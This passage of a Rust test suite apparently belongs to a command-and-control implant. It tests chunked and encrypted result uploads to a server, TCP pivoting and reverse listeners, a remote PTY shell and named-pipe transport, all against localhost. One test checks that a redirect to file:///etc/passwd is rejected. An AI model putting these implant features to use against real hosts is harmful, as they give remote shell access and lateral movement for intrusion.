        chunk_size: 1024,
        total_chunks: 3,
        ..Default::default()
    }));
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    assert_eq!(blob_finalize_of(&controls[0]).transfer_id, id);
    // Finalize ack lost with the transport: a re-init returning COMMITTED
    // finishes the transfer without another finalize.
    o.on_transport_lost();
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    assert!(matches!(controls[0].body.as_ref(), Some(pb::control_message::Body::BlobInit(_))));
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        state: "COMMITTED".into(),
        artifact_id: crate::blobout::sha256_hex(&payload),
        ..Default::default()
    }));
    assert!(o.order[0].committed);
    assert!(!o.pending());
}

#[test]
fn blob_outbox_failure_paths_timeout_and_prune() {
    let mut o = test_blob_outbox();
    let payload = blob_payload(500);
    // Init rejected outright (e.g. task already terminal).
    o.enqueue(blob_result("task-dead", payload.clone()));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        error: "task_not_active".into(),
        ..Default::default()
    }));
    assert!(o.order[0].failed);
    assert!(!o.pending());

    // A dead task is never re-enqueued while still held.
    o.enqueue(blob_result("task-dead", payload.clone()));
    assert_eq!(o.order.len(), 1);

    // Unknown-transfer BlobAck forces a BLOB_INIT resync.
    o.enqueue(blob_result("task-resync", payload.clone()));
    let id_r = o.order[1].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id_r.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        state: "INIT".into(),
        ..Default::default()
    }));
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id_r.clone(),
        error: "unknown transfer xyz".into(),
        ..Default::default()
    }));
    assert!(!o.order[1].init_ack && !o.order[1].finalized);
    let (controls, frames) = o.collect();
    assert!(frames.is_empty());
    assert!(controls.iter().any(|cm| matches!(
        cm.body.as_ref(),
        Some(pb::control_message::Body::BlobInit(i)) if i.transfer_id == id_r
    )));
    // Complete the resynced dedup transfer so it stops emitting frames.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id_r.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id_r,
        committed: true,
        state: "COMMITTED".into(),
        ..Default::default()
    }));
    assert!(o.order[1].committed);

    // Transient finalize error re-syncs via init instead of failing.
    o.enqueue(blob_result("task-retry", payload.clone()));
    let id2 = o.order[2].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let (controls, frames) = o.collect();
    assert!(frames.is_empty());
    assert!(controls.iter().any(|cm| matches!(
        cm.body.as_ref(),
        Some(pb::control_message::Body::BlobFinalize(f)) if f.transfer_id == id2
    )));
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id2.clone(),
        error: "commit failed".into(),
        ..Default::default()
    }));
    assert!(!o.order[2].failed && !o.order[2].init_ack);
    let (controls, _) = o.collect();
    assert!(controls.iter().any(|cm| matches!(
        cm.body.as_ref(),
        Some(pb::control_message::Body::BlobInit(i)) if i.transfer_id == id2
    )));
    // Aborted finalize is fatal.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id2,
        error: "sha256 mismatch".into(),
        state: "ABORTED".into(),
        ..Default::default()
    }));
    assert!(o.order[2].failed);
    // Task not active at finalize is fatal too.
    o.enqueue(blob_result("task-not-active", payload.clone()));
    let id3 = o.order[3].id.clone();
    let _ = o.collect();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id3.clone(),
        chunk_size: 1024,
        total_chunks: 1,
        dedup_hit: true,
        state: "INIT".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id3,
        error: "task_not_active".into(),
        ..Default::default()
    }));
    assert!(o.order[3].failed);

    // Stale transfers are dropped after the timeout.
    o.enqueue(blob_result("task-slow", payload.clone()));
    let id4 = o.order[4].id.clone();
    let _ = o.collect();
    assert_eq!(o.order[4].total_chunks, 1);
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id4,
        chunk_size: 1024,
        total_chunks: 1,
        state: "INIT".into(),
        ..Default::default()
    }));
    o.order[4].started_at = std::time::Instant::now() - std::time::Duration::from_secs(601);
    let (controls, frames) = o.collect();
    assert!(controls.is_empty() && frames.is_empty());
    assert!(o.order[4].failed);
    assert!(!o.pending());

    // Held transfers are bounded: finished entries are pruned oldest-first.
    o.max_held = 2;
    for i in 0..4 {
        let task = format!("task-prune-{i}");
        let p = blob_payload(200);
        o.enqueue(blob_result(&task, p.clone()));
        let idx = o.order.len() - 1;
        let id = o.order[idx].id.clone();
        let _ = o.collect();
        o.handle_control(&init_ack_cm(pb::BlobInitAck {
            transfer_id: id.clone(),
            chunk_size: 1024,
            total_chunks: 1,
            dedup_hit: true,
            state: "INIT".into(),
            ..Default::default()
        }));
        let _ = o.collect();
        o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
            transfer_id: id,
            committed: true,
            artifact_id: crate::blobout::sha256_hex(&p),
            state: "COMMITTED".into(),
            ..Default::default()
        }));
        assert!(o.order.len() <= 2, "held transfers = {} want <= 2", o.order.len());
    }
}

#[test]
fn blob_outbox_limiter_paces_uploads() {
    let mut o = test_blob_outbox();
    o.chunk_size = 1024;
    o.threshold = 1;
    o.chunks_per_poll = 1;
    let payload = blob_payload(2048);
    o.set_blob_kbps(1);
    let lim = o.limiter.as_ref().expect("limiter");
    assert_eq!(lim.rate_per_sec, 1024.0);
    assert_eq!(lim.burst, 1024.0);
    assert_eq!(lim.tokens, 1024.0);

    o.enqueue(blob_result("task-paced", payload));
    let id = o.order[0].id.clone();
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 2,
        state: "INIT".into(),
        sack_bitmap: vec![0],
        ..Default::default()
    }));
    // First chunk fits the initial one-chunk burst.
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    assert_eq!(decode_chunk(&frames[0]).chunk_index, 0);
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id.clone(),
        sack_bitmap: vec![0x01],
        chunk_size: 1024,
        total_chunks: 2,
        ..Default::default()
    }));
    // Budget exhausted: the next chunk must wait for refill.
    let (_, frames) = o.collect();
    assert!(frames.is_empty(), "limiter let a second chunk through without refill");
    // Simulate one second of refill.
    let lim = o.limiter.as_mut().unwrap();
    lim.last = lim.last.checked_sub(std::time::Duration::from_secs(1)).unwrap();
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    let c = decode_chunk(&frames[0]);
    assert_eq!(c.chunk_index, 1);
    assert!(c.last);

    // Zero removes the budget entirely.
    o.set_blob_kbps(0);
    assert!(o.limiter.is_none());
    assert!(o.limiter.as_mut().map(|l| l.allow(1 << 30)).unwrap_or(true));
}

#[test]
fn blob_outbox_rejects_out_of_range_helper_cases() {
    let mut o = test_blob_outbox();
    let payload = blob_payload(100);
    o.enqueue(blob_result("task-empty", payload));
    let id = o.order[0].id.clone();
    let _ = o.collect();
    // Init ack without chunk metadata keeps the local chunking plan.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        state: "INIT".into(),
        ..Default::default()
    }));
    let (_, frames) = o.collect();
    assert_eq!(frames.len(), 1);
    let c = decode_chunk(&frames[0]);
    assert_eq!(c.chunk_index, 0);
    assert!(c.last);
    // Error init ack clears the transfer immediately.
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        error: "unknown transfer id".into(),
        ..Default::default()
    }));
    assert!(o.order[0].failed);
    // Unknown transfer ids are ignored rather than panicking.
    o.handle_control(&blob_ack_cm(pb::BlobAck { transfer_id: "nope".into(), ..Default::default() }));
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck { transfer_id: "nope".into(), ..Default::default() }));
    o.handle_control(&pb::ControlMessage { body: None });
    assert!(!o.pending());
}

async fn read_http_req(sock: &mut tokio::net::TcpStream) -> (String, Vec<(String, String)>, Vec<u8>) {
    use tokio::io::AsyncReadExt;
    let mut buf: Vec<u8> = Vec::new();
    let mut tmp = [0u8; 4096];
    let header_end = loop {
        let n = sock.read(&mut tmp).await.expect("read headers");
        assert!(n > 0, "eof before http headers");
        buf.extend_from_slice(&tmp[..n]);
        if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            break pos + 4;
        }
    };
    let head = String::from_utf8_lossy(&buf[..header_end]).to_string();
    let mut lines = head.lines();
    let request_line = lines.next().unwrap_or("").trim().to_string();
    let mut headers = Vec::new();
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            headers.push((k.trim().to_ascii_lowercase(), v.trim().to_string()));
        }
    }
    let cl = headers
        .iter()
        .find(|(k, _)| k == "content-length")
        .and_then(|(_, v)| v.parse::<usize>().ok())
        .unwrap_or(0);
    let mut body = buf[header_end..].to_vec();
    while body.len() < cl {
        let n = sock.read(&mut tmp).await.expect("read body");
        if n == 0 {
            break;
        }
        body.extend_from_slice(&tmp[..n]);
    }
    body.truncate(cl);
    (request_line, headers, body)
}

fn header_val<'a>(headers: &'a [(String, String)], name: &str) -> Option<&'a str> {
    headers.iter().find(|(k, _)| k == name).map(|(_, v)| v.as_str())
}

#[tokio::test]
async fn blob_outbox_oob_upload_finalize_and_fallback() {
    use std::time::Duration;
    use tokio::io::AsyncWriteExt;
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let hub = tokio::spawn(async move {
        let mut captured = Vec::new();
        for _ in 0..3 {
            let (mut sock, _) = listener.accept().await.unwrap();
            let (line, headers, body) = read_http_req(&mut sock).await;
            captured.push((line, headers, body));
            sock.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                .await
                .unwrap();
        }
        captured
    });
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-oob", payload.clone()));
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    let id = o.order[0].id.clone();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        sack_bitmap: vec![0],
        oob_endpoint: format!("http://{addr}/oob/offer-tid-1"),
        oob_token: "tok-abc".into(),
        oob_chunk_size: 1024,
        oob_chunk_count: 3,
        oob_transfer_id: "offer-tid-1".into(),
        ..Default::default()
    }));
    assert!(o.order[0].oob_active);
    assert_eq!(o.order[0].oob_key.len(), 32);
    // Waiting for upload_oob: no in-band chunks or finalize yet.
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 0));
    let http = reqwest::Client::builder()
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();
    o.upload_oob(&http).await;
    assert!(
        o.order[0].oob_uploaded && !o.order[0].oob_disabled,
        "upload error: {}",
        o.order[0].last_error
    );
    let captured = hub.await.unwrap();
    assert_eq!(captured.len(), 3);
    let key = o.order[0].oob_key.clone();
    for (i, (line, headers, body)) in captured.iter().enumerate() {
        assert_eq!(line.as_str(), format!("PUT /oob/offer-tid-1/{i} HTTP/1.1").as_str());
        assert_eq!(header_val(headers, "authorization"), Some("Bearer tok-abc"));
        let start = i * 1024;
        let end = (start + 1024).min(payload.len());
        let opened = crate::blobout::open_oob_chunk(&key, "offer-tid-1", i as u32, body).expect("decrypt chunk");
        assert_eq!(opened, payload[start..end]);
    }
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (1, 0));
    let fin = blob_finalize_of(&controls[0]);
    assert_eq!(fin.transfer_id, id);
    assert_eq!(fin.oob_key, key);
    o.handle_control(&finalize_ack_cm(pb::BlobFinalizeAck {
        transfer_id: id,
        committed: true,
        state: "COMMITTED".into(),
        ..Default::default()
    }));
    assert!(o.order[0].committed);

    // Fallback: a failed OOB upload disables OOB and resumes the in-band path
    // under the same transfer id.
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-oob-fallback", payload));
    let _ = o.collect();
    let id = o.order[0].id.clone();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id.clone(),
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        oob_endpoint: "http://127.0.0.1:1/oob/deadbeef".into(),
        oob_token: "tok".into(),
        oob_chunk_size: 65536,
        oob_chunk_count: 1,
        oob_transfer_id: "deadbeef".into(),
        ..Default::default()
    }));
    let fast = reqwest::Client::builder()
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_millis(500))
        .build()
        .unwrap();
    o.upload_oob(&fast).await;
    assert!(o.order[0].oob_disabled);
    assert!(!o.order[0].oob_active);
    assert!(!o.order[0].oob_uploaded);
    let (controls, frames) = o.collect();
    assert_eq!((controls.len(), frames.len()), (0, 2));
    for f in &frames {
        assert_eq!(decode_chunk(f).transfer_id, id);
    }
    o.handle_control(&blob_ack_cm(pb::BlobAck {
        transfer_id: id,
        sack_bitmap: vec![0x07],
        ..Default::default()
    }));
    let (controls, _) = o.collect();
    assert_eq!(controls.len(), 1);
    assert!(blob_finalize_of(&controls[0]).oob_key.is_empty());
}

#[tokio::test]
async fn blob_outbox_oob_follows_307_without_leaking_bearer_token() {
    use std::time::Duration;
    use tokio::io::AsyncWriteExt;
    let storage = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let storage_addr = storage.local_addr().unwrap();
    let storage_task = tokio::spawn(async move {
        let (mut sock, _) = storage.accept().await.unwrap();
        let (line, headers, body) = read_http_req(&mut sock).await;
        sock.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
            .await
            .unwrap();
        (line, headers, body)
    });
    let hub = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let hub_addr = hub.local_addr().unwrap();
    let location = format!("http://{storage_addr}/bucket/key?X-Amz-Signature=test");
    let hub_task = tokio::spawn(async move {
        let (mut sock, _) = hub.accept().await.unwrap();
        let (line, headers, body) = read_http_req(&mut sock).await;
        let resp = format!(
            "HTTP/1.1 307 Temporary Redirect\r\nLocation: {location}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
        );
        sock.write_all(resp.as_bytes()).await.unwrap();
        (line, headers, body)
    });
    let mut o = test_blob_outbox();
    let payload = blob_payload(2500);
    o.enqueue(blob_result("task-redirect", payload.clone()));
    let _ = o.collect();
    let id = o.order[0].id.clone();
    o.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id,
        chunk_size: 1024,
        total_chunks: 3,
        state: "INIT".into(),
        oob_endpoint: format!("http://{hub_addr}/oob/tid"),
        oob_token: "oob-token".into(),
        oob_chunk_size: 60000,
        oob_chunk_count: 1,
        oob_transfer_id: "tid".into(),
        ..Default::default()
    }));
    let _ = o.collect();
    let http = reqwest::Client::builder()
        .no_proxy()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();
    o.upload_oob(&http).await;
    assert!(
        o.order[0].oob_uploaded && !o.order[0].oob_disabled,
        "upload error: {}",
        o.order[0].last_error
    );
    let (hub_line, hub_headers, hub_body) = hub_task.await.unwrap();
    assert_eq!(hub_line, "PUT /oob/tid/0 HTTP/1.1");
    assert_eq!(header_val(&hub_headers, "authorization"), Some("Bearer oob-token"));
    assert!(!hub_body.is_empty());
    let (st_line, st_headers, st_body) = storage_task.await.unwrap();
    assert_eq!(st_line, "PUT /bucket/key?X-Amz-Signature=test HTTP/1.1");
    assert_eq!(header_val(&st_headers, "authorization"), None, "bearer token leaked across redirect");
    let opened = crate::blobout::open_oob_chunk(&o.order[0].oob_key, "tid", 0, &st_body).expect("decrypt redirected body");
    assert_eq!(opened, payload);

    // Redirects to non-http(s) schemes are rejected and disable OOB.
    let bad = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let bad_addr = bad.local_addr().unwrap();
    let bad_task = tokio::spawn(async move {
        let (mut sock, _) = bad.accept().await.unwrap();
        let _ = read_http_req(&mut sock).await;
        sock.write_all(
            b"HTTP/1.1 302 Found\r\nLocation: file:///etc/passwd\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
        )
        .await
        .unwrap();
    });
    let mut o2 = test_blob_outbox();
    o2.enqueue(blob_result("task-bad-scheme", blob_payload(500)));
    let _ = o2.collect();
    let id2 = o2.order[0].id.clone();
    o2.handle_control(&init_ack_cm(pb::BlobInitAck {
        transfer_id: id2,
        chunk_size: 1024,
        total_chunks: 1,
        state: "INIT".into(),
        oob_endpoint: format!("http://{bad_addr}/oob/x"),
        oob_token: "t".into(),
        oob_chunk_size: 65536,
        oob_chunk_count: 1,
        oob_transfer_id: "x".into(),
        ..Default::default()
    }));
    let _ = o2.collect();
    o2.upload_oob(&http).await;
    bad_task.await.unwrap();
    assert!(o2.order[0].oob_disabled && !o2.order[0].oob_active);
    assert!(
        o2.order[0].last_error.contains("unsupported redirect scheme"),
        "err={}",
        o2.order[0].last_error
    );
}

// ---------------------------------------------------------------------------
// Phase 3 batch 2: Pivot / Relay / PTY / named-pipe P2P
// ---------------------------------------------------------------------------

/// Tests that touch the process-global P2P/relay manager must not interleave
/// their listener start/close sequences.
static P2P_GLOBAL_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

fn pivot_frame(stream_id: u32, body: pb::pivot_message::Body, seq: u64) -> pb::Frame {
    let payload = pb::PivotMessage { body: Some(body) }.encode_to_vec();
    let header = pb::FrameHeader {
        version: 1,
        r#type: pb::FrameType::Pivot as i32,
        priority: pb::FramePriority::Pivot as i32,
        stream_id: stream_id as u64,
        sequence: seq,
        task_id: String::new(),
        trace: None,
        payload_size: payload.len() as u32,
        flags: 0,
    };
    pb::Frame { header: Some(header), payload }
}

fn relay_frame(body: pb::relay_message::Body, seq: u64) -> pb::Frame {
    let payload = pb::RelayMessage { body: Some(body) }.encode_to_vec();
    let header = pb::FrameHeader {
        version: 1,
        r#type: pb::FrameType::Relay as i32,
        priority: pb::FramePriority::Pivot as i32,
        stream_id: 1,
        sequence: seq,
        task_id: String::new(),
        trace: None,
        payload_size: payload.len() as u32,
        flags: 0,
    };
    pb::Frame { header: Some(header), payload }
}

fn decode_pivot_frames(frames: &[pb::Frame]) -> Vec<(u32, pb::pivot_message::Body)> {
    let mut out = Vec::new();
    for f in frames {
        let Some(h) = f.header.as_ref() else { continue };
        if h.r#type != pb::FrameType::Pivot as i32 {
            continue;
        }
        let Ok(msg) = pb::PivotMessage::decode(f.payload.as_slice()) else { continue };
        if let Some(body) = msg.body {
            out.push((h.stream_id as u32, body));
        }
    }
    out
}

fn decode_relay_frames(frames: &[pb::Frame]) -> Vec<pb::relay_message::Body> {
    let mut out = Vec::new();
    for f in frames {
        let Some(h) = f.header.as_ref() else { continue };
        if h.r#type != pb::FrameType::Relay as i32 {
            continue;
        }
        let Ok(msg) = pb::RelayMessage::decode(f.payload.as_slice()) else { continue };
        if let Some(body) = msg.body {
            out.push(body);
        }
    }
    out
}

async fn collect_pivot_until<F>(
    mgr: &std::sync::Arc<crate::pivot::PivotManager>,
    seen: &mut Vec<(u32, pb::pivot_message::Body)>,
    timeout_ms: u64,
    mut done: F,
) -> bool
where
    F: FnMut(&[(u32, pb::pivot_message::Body)]) -> bool,
{
    let deadline = tokio::time::Instant::now() + std::time::Duration::from_millis(timeout_ms);
    loop {
        let frames = mgr.drain_outbound(64, 1 << 20);
        seen.extend(decode_pivot_frames(&frames));
        if done(seen) {
            return true;
        }
        if tokio::time::Instant::now() >= deadline {
            return false;
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
}

async fn spawn_echo_server() -> (u16, tokio::task::JoinHandle<()>) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let ln = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = ln.local_addr().unwrap().port();
    let handle = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = ln.accept().await else { return };
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                loop {
                    match s.read(&mut buf).await {
                        Ok(0) | Err(_) => return,
                        Ok(n) => {
                            if s.write_all(&buf[..n]).await.is_err() {
                                return;
                            }
                        }
                    }
                }
            });
        }
    });
    (port, handle)
}

#[tokio::test]
async fn pivot_tcp_stream_round_trip_credit_and_close() {
    use std::sync::Arc;
    use std::time::Duration;
    let (port, _echo) = spawn_echo_server().await;
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    let open = pb::PivotOpen {
        protocol: "tcp".into(),
        host: "127.0.0.1".into(),
        port: port as u32,
        ..Default::default()
    };
    mgr.handle_frame(pivot_frame(1, pb::pivot_message::Body::Open(open), 1));
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 1
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if r.ok))).await,
        "no open result"
    );
    assert_eq!(mgr.active(), 1);

    // Data flows to the target and echoes back; the writer returns credit once
    // the target socket write succeeds.
    mgr.handle_frame(pivot_frame(
        1,
        pb::pivot_message::Body::Data(pb::PivotData { data: b"hello-pivot".to_vec() }),
        2,
    ));
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 1
            && matches!(b, pb::pivot_message::Body::Data(d) if d.data == b"hello-pivot"))).await,
        "no echoed data"
    );
    assert!(seen.iter().any(|(id, b)| *id == 1
        && matches!(b, pb::pivot_message::Body::Credit(c) if c.credit_bytes == 11)));

    // Half-close flushes the writer, the echo peer sees EOF, and the reader
    // reports a half-close close frame before tearing the stream down.
    mgr.handle_frame(pivot_frame(
        1,
        pb::pivot_message::Body::Close(pb::PivotClose { half_close: true, is_reset: false }),
        3,
    ));
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 1
            && matches!(b, pb::pivot_message::Body::Close(_)))).await,
        "no close frame"
    );
    let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
    while mgr.active() != 0 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 0);

    // Opening a closed port returns ok=false with an error message.
    let closed_port = {
        let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        l.local_addr().unwrap().port()
    };
    mgr.handle_frame(pivot_frame(
        2,
        pb::pivot_message::Body::Open(pb::PivotOpen {
            protocol: "tcp".into(),
            host: "127.0.0.1".into(),
            port: closed_port as u32,
            ..Default::default()
        }),
        4,
    ));
    let mut seen2 = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen2, 5000, |s| s.iter().any(|(id, b)| *id == 2
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if !r.ok && !r.error.is_empty()))).await,
        "no failure open result"
    );
    // Frames for unknown streams are ignored.
    mgr.handle_frame(pivot_frame(
        99,
        pb::pivot_message::Body::Credit(pb::PivotCredit { credit_bytes: 10 }),
        5,
    ));
    mgr.handle_frame(pivot_frame(
        99,
        pb::pivot_message::Body::Data(pb::PivotData { data: b"x".to_vec() }),
        6,
    ));
    mgr.handle_frame(pivot_frame(
        99,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: true, half_close: false }),
        7,
    ));
    assert!(!mgr.pending());
    mgr.close_all();
}

#[tokio::test]
async fn pivot_reverse_listener_accepts_inbound_stream() {
    use std::sync::Arc;
    use std::time::Duration;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = probe.local_addr().unwrap().port();
    drop(probe);
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    mgr.handle_frame(pivot_frame(
        7,
        pb::pivot_message::Body::Open(pb::PivotOpen {
            protocol: "reverse".into(),
            host: "127.0.0.1".into(),
            port: port as u32,
            ..Default::default()
        }),
        1,
    ));
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == 7
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if r.ok))).await,
        "no reverse listener open result"
    );

    // An inbound connection to the target-side listener opens an even
    // implant-initiated stream referencing the listener control stream.
    let mut client = tokio::net::TcpStream::connect(("127.0.0.1", port as u16)).await.unwrap();
    let mut accepted_id = 0u32;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < deadline && accepted_id == 0 {
        for (id, body) in decode_pivot_frames(&mgr.drain_outbound(64, 1 << 20)) {
            if let pb::pivot_message::Body::OpenResult(r) = &body {
                if r.ok && r.parent_stream_id == 7 {
                    assert_eq!(id % 2, 0, "reverse stream ids must be even");
                    assert!(!r.peer.is_empty());
                    accepted_id = id;
                }
            }
        }
        if accepted_id == 0 {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    }
    assert_ne!(accepted_id, 0, "no reverse stream opened");

    mgr.handle_frame(pivot_frame(
        accepted_id,
        pb::pivot_message::Body::Data(pb::PivotData { data: b"inbound".to_vec() }),
        10,
    ));
    let mut buf = vec![0u8; 7];
    tokio::time::timeout(Duration::from_secs(3), client.read_exact(&mut buf))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(&buf, b"inbound");
    client.write_all(b"reply").await.unwrap();
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 3000, |s| s.iter().any(|(id, b)| *id == accepted_id
            && matches!(b, pb::pivot_message::Body::Data(d) if d.data == b"reply"))).await,
        "no reverse data out"
    );

    // Resetting the accepted stream removes it; closing the listener control
    // stream removes the listener itself.
    mgr.handle_frame(pivot_frame(
        accepted_id,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: true, half_close: false }),
        11,
    ));
    let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
    while mgr.active() > 1 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 1);
    mgr.handle_frame(pivot_frame(
        7,
        pb::pivot_message::Body::Close(pb::PivotClose { is_reset: false, half_close: false }),
        12,
    ));
    let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
    while mgr.active() != 0 && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(mgr.active(), 0);
    tokio::time::sleep(Duration::from_millis(150)).await;
    assert!(tokio::net::TcpStream::connect(("127.0.0.1", port as u16)).await.is_err());
    mgr.close_all();
}

#[test]
fn config_pipe_endpoint_transport_and_target_host() {
    let raw = serde_json::json!({
        "listener_id": "l-1",
        "server_url": "pipe://cs-lab",
        "implant_uuid": "imp-1",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg: ImplantConfig = serde_json::from_value(raw).unwrap();
    let eps = cfg.endpoint_states();
    assert_eq!(eps.len(), 1);
    assert_eq!(eps[0].transport, "pipe");
    assert_eq!(cfg.target_host().as_deref(), Some("pipe.local"));
    let raw2 = serde_json::json!({
        "server_url": "\\\\.\\pipe\\cs-lab",
        "private_key": b64(&[1u8; 32]),
        "server_public_key": b64(&[2u8; 32])
    });
    let cfg2: ImplantConfig = serde_json::from_value(raw2).unwrap();
    assert_eq!(cfg2.endpoint_states()[0].transport, "pipe");
    assert_eq!(crate::pipe::normalize_pipe_path("cs-lab").unwrap(), "\\\\.\\pipe\\cs-lab");
    assert_eq!(crate::pipe::normalize_pipe_path("\\\\.\\PIPE\\cs-lab").unwrap(), "\\\\.\\PIPE\\cs-lab");
    assert!(crate::pipe::normalize_pipe_path("  ").is_err());
}

#[cfg(any(windows, target_os = "linux"))]
#[tokio::test]
async fn pivot_pty_stream_shell_round_trip_and_resize() {
    use std::sync::Arc;
    use std::time::Duration;
    let mgr = Arc::new(crate::pivot::PivotManager::new());
    let open = pb::PivotOpen {
        protocol: "pty".into(),
        cols: 80,
        rows: 24,
        term: "xterm-256color".into(),
        ..Default::default()
    };
    mgr.handle_frame(pivot_frame(3, pb::pivot_message::Body::Open(open), 1));
    let mut seen = Vec::new();
    assert!(
        collect_pivot_until(&mgr, &mut seen, 5000, |s| s.iter().any(|(id, b)| *id == 3
            && matches!(b, pb::pivot_message::Body::OpenResult(r) if r.ok && r.pid > 0 && !r.shell.is_empty()))).await,
        "pty open failed"
    );
    assert_eq!(mgr.pty_active(), 1);
    let cmd: &[u8] = if cfg!(windows) {
        b"echo pty-hello-rs\r\n"
    } else {
        b"echo pty-hello-rs\n"
    };
    mgr.handle_frame(pivot_frame(
        3,
        pb::pivot_message::Body::Data(pb::PivotData { data: cmd.to_vec() }),
        2,
    ));
    let mut out_bytes: Vec<u8> = Vec::new();
    let mut found = false;
    let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
